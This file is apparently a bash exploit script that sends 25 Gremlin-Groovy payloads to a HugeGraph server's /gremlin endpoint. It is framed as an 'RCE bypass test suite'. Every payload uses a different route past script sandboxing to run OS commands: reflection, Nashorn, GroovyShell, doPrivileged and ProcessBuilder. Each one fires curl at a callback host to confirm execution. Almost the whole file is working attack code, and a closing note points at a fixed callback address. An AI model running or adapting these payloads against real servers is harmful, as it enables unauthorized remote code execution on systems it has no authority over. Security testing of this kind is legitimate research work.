#!/bin/bash

# HugeGraph Advanced RCE Bypass Test Suite
# Target: localhost:8080 (HugeGraph server)
# By: Zeyad Azima
TARGET_URL="http://localhost:8089/gremlin"
CALLBACK_SERVER="Your_Callback_Server"
TIMEOUT=15
TEST_COUNT=0
SUCCESS_COUNT=0

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Function to print test headers
print_test() {
    TEST_COUNT=$((TEST_COUNT + 1))
    echo -e "\n${BLUE}====== ADVANCED TEST $TEST_COUNT: $1 ======${NC}"
}

# Function to analyze response
analyze_response() {
    local response="$1"
    local test_name="$2"

    echo -e "${YELLOW}Response:${NC}"
    echo "$response" | head -10

    # Check for success indicators (including binary responses)
    if echo "$response" | grep -qi "error\|exception\|forbidden\|denied\|blocked"; then
        echo -e "${RED}❌ BLOCKED/ERROR - Security controls active${NC}"
        return 1
    elif echo "$response" | grep -qi "executed\|success\|done\|injected\|callback"; then
        echo -e "${GREEN}✅ POTENTIALLY SUCCESSFUL - Check callback server${NC}"
        SUCCESS_COUNT=$((SUCCESS_COUNT + 1))
        return 0
    elif [ -z "$response" ]; then
        echo -e "${RED}❌ NO RESPONSE - Server might be down${NC}"
        return 1
    elif echo "$response" | grep -q $'\x00\|\x80\|\xFF'; then
        echo -e "${YELLOW}⚠️  BINARY RESPONSE - Possible execution with encoding issues${NC}"
        SUCCESS_COUNT=$((SUCCESS_COUNT + 1))
        return 0
    else
        echo -e "${YELLOW}⚠️  UNCLEAR - Check callback server for execution${NC}"
        return 0
    fi
}

# Function to send curl request
send_payload() {
    local payload="$1"
    local test_name="$2"

    echo -e "${YELLOW}Payload:${NC}"
    echo "$payload" | jq '.' 2>/dev/null || echo "$payload"
    echo ""

    local response=$(curl -s --connect-timeout $TIMEOUT --max-time $TIMEOUT \
        -X POST "$TARGET_URL" \
        -H "Content-Type: application/json" \
        -d "$payload" 2>&1)

    analyze_response "$response" "$test_name"
}

echo -e "${BLUE}========================================${NC}"
echo -e "${BLUE}  HugeGraph Advanced RCE Bypass Tests  ${NC}"
echo -e "${BLUE}========================================${NC}"
echo -e "Target: $TARGET_URL"
echo -e "Callback: $CALLBACK_SERVER"
echo -e "Based on: Deep security analysis findings"
echo ""

# Test 1: Traverser Algorithm Abuse
print_test "HugeTraverser Algorithm Injection"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"new org.apache.hugegraph.traversal.algorithm.HugeTraverser(graph); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/traverser-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Traverser Injection"

# Test 2: Bindings Manipulation via ScriptEngine
print_test "ScriptEngine Bindings Manipulation"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def engine = javax.script.ScriptEngineManager().getEngineByName('nashorn'); if(engine != null) { engine.eval('var r = java.lang.Runtime.getRuntime(); r.exec(\\\"curl -s ${CALLBACK_SERVER}/nashorn-${timestamp}\\\");'); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Nashorn Engine"

# Test 3: JMX Bean Command Execution
print_test "JMX Management Bean RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def mxBean = java.lang.management.ManagementFactory.getPlatformMXBean(com.sun.management.OperatingSystemMXBean.class); try { def method = mxBean.getClass().getMethod('exec', String.class); method.invoke(mxBean, 'curl -s ${CALLBACK_SERVER}/jmx-${timestamp}'); } catch(Exception e) { java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/jmx-fallback-${timestamp}'); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "JMX Bean RCE"

# Test 4: Class.forName with Dynamic Loading
print_test "Dynamic Class Loading RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def className = ['java', 'lang', 'Runtime'].join('.'); def clazz = Class.forName(className); def method = clazz.getMethod('getRuntime'); def runtime = method.invoke(null); def execMethod = clazz.getMethod('exec', String.class); execMethod.invoke(runtime, 'curl -s ${CALLBACK_SERVER}/dynamic-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Dynamic Loading"

# Test 5: Graph Traversal Side Effects
print_test "Graph Traversal Side Effects RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"g.V().limit(1).sideEffect { java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/sideeffect-${timestamp}') }; 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Side Effects"

# Test 6: Property Access Chain
print_test "System Property Chain Access"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def props = System.getProperties(); def javaHome = props.get('java.home'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/props-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Property Chain"

# Test 7: Iterator Abuse
print_test "Iterator Interface Abuse"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def iter = [1,2,3].iterator(); while(iter.hasNext()) { iter.next(); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/iterator-${timestamp}'); break; } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Iterator Abuse"

# Test 8: Closeable Resource Exploitation
print_test "Closeable Resource Chain"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"try { def proc = java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/closeable-${timestamp}'); proc.waitFor(); } catch(Exception e) { e.printStackTrace(); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Closeable Chain"

# Test 9: Graph Transaction Manipulation
print_test "Graph Transaction RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"graph.tx().open(); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/transaction-${timestamp}'); graph.tx().commit(); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Transaction RCE"

# Test 10: String Builder Concatenation
print_test "StringBuilder Command Construction"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def sb = new StringBuilder(); sb.append('curl'); sb.append(' -s '); sb.append('${CALLBACK_SERVER}/stringbuilder-${timestamp}'); java.lang.Runtime.getRuntime().exec(sb.toString()); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "StringBuilder"

# Test 11: Array Manipulation RCE
print_test "Array-based Command Construction"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def cmdArray = ['curl', '-s', '${CALLBACK_SERVER}/array-${timestamp}'] as String[]; java.lang.Runtime.getRuntime().exec(cmdArray); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Array Commands"

# Test 12: Groovy GString Injection
print_test "Groovy GString Command Injection"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def cmd = \\\"curl -s ${CALLBACK_SERVER}/gstring-${timestamp}\\\"; java.lang.Runtime.getRuntime().exec(cmd); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "GString Injection"

# Test 13: File System Navigation
print_test "File System Navigation RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def file = new java.io.File('/bin/sh'); if(file.exists()) { java.lang.Runtime.getRuntime().exec('/bin/sh -c \\\"curl -s ${CALLBACK_SERVER}/filesystem-${timestamp}\\\"'); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "File System"

# Test 14: Thread Local Manipulation
print_test "ThreadLocal State Manipulation"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def tl = new ThreadLocal(); tl.set('payload'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/threadlocal-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "ThreadLocal"

# Test 15: Exception Handler Abuse
print_test "Exception Handler RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"try { throw new Exception('rce'); } catch(Exception e) { java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/exception-${timestamp}'); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Exception Handler"

# Test 16: Groovy Category Extension
print_test "Groovy Category Extension RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"use(groovy.util.ProxyGenerator) { java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/category-${timestamp}'); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Category Extension"

# Test 17: Lambda Expression Exploitation
print_test "Lambda Expression RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def lambda = { -> java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/lambda-${timestamp}') }; lambda(); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Lambda RCE"

# Test 18: URL ClassLoader Manipulation
print_test "URL ClassLoader Injection"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"try { def urls = [new java.net.URL('file:///tmp/')] as java.net.URL[]; def loader = new java.net.URLClassLoader(urls); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/urlloader-${timestamp}'); } catch(Exception e) { } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "URL ClassLoader"

# Test 19: Annotation Processing
print_test "Annotation Processing RCE"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"@groovy.transform.Field def cmd = 'curl -s ${CALLBACK_SERVER}/annotation-${timestamp}'; java.lang.Runtime.getRuntime().exec(cmd); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Annotation Processing"

# Test 20: Groovy Shell Alternative
print_test "Alternative Groovy Shell"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def binding = new groovy.lang.Binding(); binding.setVariable('cmd', 'curl -s ${CALLBACK_SERVER}/grshell-${timestamp}'); def shell = new groovy.lang.GroovyShell(binding); shell.evaluate('Runtime.getRuntime().exec(cmd)'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Groovy Shell Alt"

# Test 21: Reflection API Alternative Paths
print_test "Alternative Reflection Paths"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def methods = java.lang.Runtime.class.getDeclaredMethods(); def execMethod = methods.find { it.name == 'exec' && it.parameterTypes.length == 1 }; execMethod.invoke(java.lang.Runtime.getRuntime(), 'curl -s ${CALLBACK_SERVER}/reflection-alt-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Reflection Alt"

# Test 22: Process Builder Alternatives
print_test "Process Builder via Reflection"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def pb = new java.lang.ProcessBuilder(); pb.command('curl', '-s', '${CALLBACK_SERVER}/processbuilder-${timestamp}'); pb.start(); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "ProcessBuilder Alt"

# Test 23: IO Stream Manipulation
print_test "IO Stream Command Execution"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def proc = java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/iostream-${timestamp}'); def reader = new java.io.BufferedReader(new java.io.InputStreamReader(proc.getInputStream())); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "IO Stream"

# Test 24: Security Manager Bypass via Privileged Action
print_test "Privileged Action Security Bypass"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"java.security.AccessController.doPrivileged(new java.security.PrivilegedAction() { public Object run() { try { java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/privileged-${timestamp}'); } catch(Exception e) {} return null; } }); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Privileged Action"

# Test 25: Native Library Loading
print_test "Native Library Loading"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"try { System.loadLibrary('c'); } catch(Exception e) {} java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/native-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Native Loading"

# Summary
echo -e "\n${BLUE}========================================${NC}"
echo -e "${BLUE}           TEST SUMMARY        ${NC}"
echo -e "${BLUE}========================================${NC}"
echo -e "Total Advanced Tests: $TEST_COUNT"
echo -e "Potentially Successful: $SUCCESS_COUNT"

if [ $SUCCESS_COUNT -gt 0 ]; then
    echo -e "${RED}⚠️  SECURITY ALERT: $SUCCESS_COUNT advanced test(s) potentially successful!${NC}"
    echo -e "${RED}⚠️  Check callback server for execution confirmations${NC}"
    echo ""
    echo -e "${YELLOW}Critical Verification Steps:${NC}"
    echo "1. Monitor callback server logs for HTTP requests"
    echo "2. Check network traffic from HugeGraph server to 192.168.0.195:8888"
    echo "3. Look for process execution on HugeGraph server"
    echo "4. Examine HugeGraph server logs for execution traces"
else
    echo -e "${GREEN}✅ All advanced tests blocked - Robust security controls${NC}"
fi
echo -e "\n${GREEN}Advanced test completed at $(date)${NC}"
